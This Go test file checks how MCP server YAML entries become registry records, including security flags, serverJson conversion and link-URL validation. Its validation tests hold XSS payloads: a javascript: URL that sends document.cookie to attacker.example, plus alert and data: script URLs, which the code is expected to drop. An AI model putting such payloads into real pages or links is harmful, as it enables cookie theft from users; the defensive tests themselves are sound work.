func TestYamlMCPServerSecurityIndicatorsPartial(t *testing.T) {
	trueVal := true
	yamlServer := &yamlMCPServer{
		Name: "test-server",
		SecurityIndicators: &yamlMCPSecurityIndicator{
			VerifiedSource: &trueVal,
			// SecureEndpoint, Sast, ReadOnlyTools intentionally unset
		},
	}

	record := yamlServer.ToMCPServerProviderRecord()

	require.NotNil(t, record.Server)
	require.Nil(t, record.Error)

	props := record.Server.GetProperties()
	require.NotNil(t, props)

	boolProps := make(map[string]bool)
	for _, p := range *props {
		if p.BoolValue != nil {
			boolProps[p.Name] = *p.BoolValue
		}
	}

	assert.True(t, boolProps["verifiedSource"], "verifiedSource should be true")
	_, hasSecureEndpoint := boolProps["secureEndpoint"]
	assert.False(t, hasSecureEndpoint, "secureEndpoint should not be present when unset")
	_, hasSast := boolProps["sast"]
	assert.False(t, hasSast, "sast should not be present when unset")
	_, hasReadOnlyTools := boolProps["readOnlyTools"]
	assert.False(t, hasReadOnlyTools, "readOnlyTools should not be present when unset")
}

func TestYamlMCPServerServerJSONConversion(t *testing.T) {
	yamlServer := &yamlMCPServer{
		Name: "server-json-test",
		ServerJSON: map[string]any{
			"$schema":     "https://static.modelcontextprotocol.io/schemas/2025-12-11/server.schema.json",
			"name":        "com.example/test-server",
			"description": "A test MCP server",
			"version":     "1.0.0",
			"repository": map[string]any{
				"url":    "https://github.com/example/test-server",
				"source": "github",
			},
			"packages": []any{
				map[string]any{
					"registryType": "oci",
					"identifier":   "registry.example.com/test-server:1.0",
					"transport": map[string]any{
						"type": "streamable-http",
						"url":  "http://localhost:8080/mcp",
					},
				},
			},
			"_meta": map[string]any{
				"org.kubeflow.hub/mcp-runtime": map[string]any{
					"defaultPort": 8080,
				},
			},
		},
	}

	record := yamlServer.ToMCPServerProviderRecord()
	assert.Nil(t, record.Error)
	assert.NotNil(t, record.Server)

	props := record.Server.GetProperties()
	require.NotNil(t, props)

	var serverJsonStr *string
	for _, prop := range *props {
		if prop.Name == "serverJson" && prop.StringValue != nil {
			serverJsonStr = prop.StringValue
			break
		}
	}
	require.NotNil(t, serverJsonStr, "serverJson property should be set")

	var parsed map[string]any
	err := json.Unmarshal([]byte(*serverJsonStr), &parsed)
	require.NoError(t, err)

	assert.Equal(t, "com.example/test-server", parsed["name"])
	assert.Equal(t, "1.0.0", parsed["version"])

	repo, ok := parsed["repository"].(map[string]any)
	require.True(t, ok)
	assert.Equal(t, "github", repo["source"])

	packages, ok := parsed["packages"].([]any)
	require.True(t, ok)
	require.Len(t, packages, 1)

	meta, ok := parsed["_meta"].(map[string]any)
	require.True(t, ok)
	_, ok = meta["org.kubeflow.hub/mcp-runtime"]
	assert.True(t, ok, "_meta should contain mcp-runtime key")
}

func TestYamlMCPServerServerJSONNil(t *testing.T) {
	yamlServer := &yamlMCPServer{
		Name: "no-server-json",
	}

	record := yamlServer.ToMCPServerProviderRecord()
	assert.Nil(t, record.Error)

	props := record.Server.GetProperties()
	require.NotNil(t, props)

	for _, prop := range *props {
		assert.NotEqual(t, "serverJson", prop.Name,
			"serverJson property should not be set when ServerJSON is nil")
	}
}

func TestYamlMCPServerLinkURIValidation(t *testing.T) {
	findProp := func(t *testing.T, record MCPServerProviderRecord, name string) *string {
		t.Helper()
		require.NotNil(t, record.Server)
		require.NotNil(t, record.Server.Properties)
		for _, prop := range *record.Server.Properties {
			if prop.Name == name {
				return prop.StringValue
			}
		}
		return nil
	}

	tests := []struct {
		name string
		prop string
		set  func(*yamlMCPServer, string)
	}{
		{"license_link", "license_link", func(s *yamlMCPServer, v string) { s.LicenseLink = &v }},
		{"documentationUrl", "documentationUrl", func(s *yamlMCPServer, v string) { s.DocumentationUrl = &v }},
		{"repositoryUrl", "repositoryUrl", func(s *yamlMCPServer, v string) { s.RepositoryUrl = &v }},
		{"sourceCode", "sourceCode", func(s *yamlMCPServer, v string) { s.SourceCode = &v }},
	}

	for _, tc := range tests {
		t.Run(tc.name+" with https URL is stored", func(t *testing.T) {
			server := &yamlMCPServer{Name: "server-valid-link"}
			tc.set(server, "https://example.com/page")

			record := server.ToMCPServerProviderRecord()
			require.Nil(t, record.Error)
			require.NotNil(t, record.Server)

			value := findProp(t, record, tc.prop)
			require.NotNil(t, value, "%s should be stored", tc.prop)
			assert.Equal(t, "https://example.com/page", *value)
		})

		t.Run(tc.name+" with javascript URL is dropped", func(t *testing.T) {
			server := &yamlMCPServer{Name: "server-script-link"}
			tc.set(server, "javascript:fetch('https://attacker.example/'+document.cookie)")

			record := server.ToMCPServerProviderRecord()
			require.Nil(t, record.Error)
			require.NotNil(t, record.Server)

			assert.Nil(t, findProp(t, record, tc.prop),
				"a javascript: %s must not be served to clients as a link target", tc.prop)
		})
	}
}

// sourceCode is documented as a source code location that may be a bare
// "org/repo" reference rather than a URL, so it is not held to the http(s)
// requirement the other link properties are.
func TestYamlMCPServerSourceCodeReference(t *testing.T) {
	sourceCodeProp := func(t *testing.T, record MCPServerProviderRecord) *string {
		t.Helper()
		require.NotNil(t, record.Server)
		require.NotNil(t, record.Server.Properties)
		for _, prop := range *record.Server.Properties {
			if prop.Name == "sourceCode" {
				return prop.StringValue
			}
		}
		return nil
	}

	tests := []struct {
		name  string
		value string
		kept  bool
	}{
		{name: "bare org/repo reference", value: "google/mcp", kept: true},
		{name: "host-qualified reference", value: "github.com/google/mcp", kept: true},
		{name: "https URL", value: "https://github.com/google/mcp", kept: true},
		{name: "javascript URL", value: "javascript:alert(1)", kept: false},
		{name: "data URL", value: "data:text/html,<script>alert(1)</script>", kept: false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			value := tt.value
			server := &yamlMCPServer{Name: "server-source-code", SourceCode: &value}

			record := server.ToMCPServerProviderRecord()
			require.Nil(t, record.Error)

			stored := sourceCodeProp(t, record)
			if tt.kept {
				require.NotNil(t, stored, "sourceCode %q should be stored", tt.value)
				assert.Equal(t, tt.value, *stored)
			} else {
				assert.Nil(t, stored, "sourceCode %q must not be served to clients as a link target", tt.value)
			}
		})
	}
}
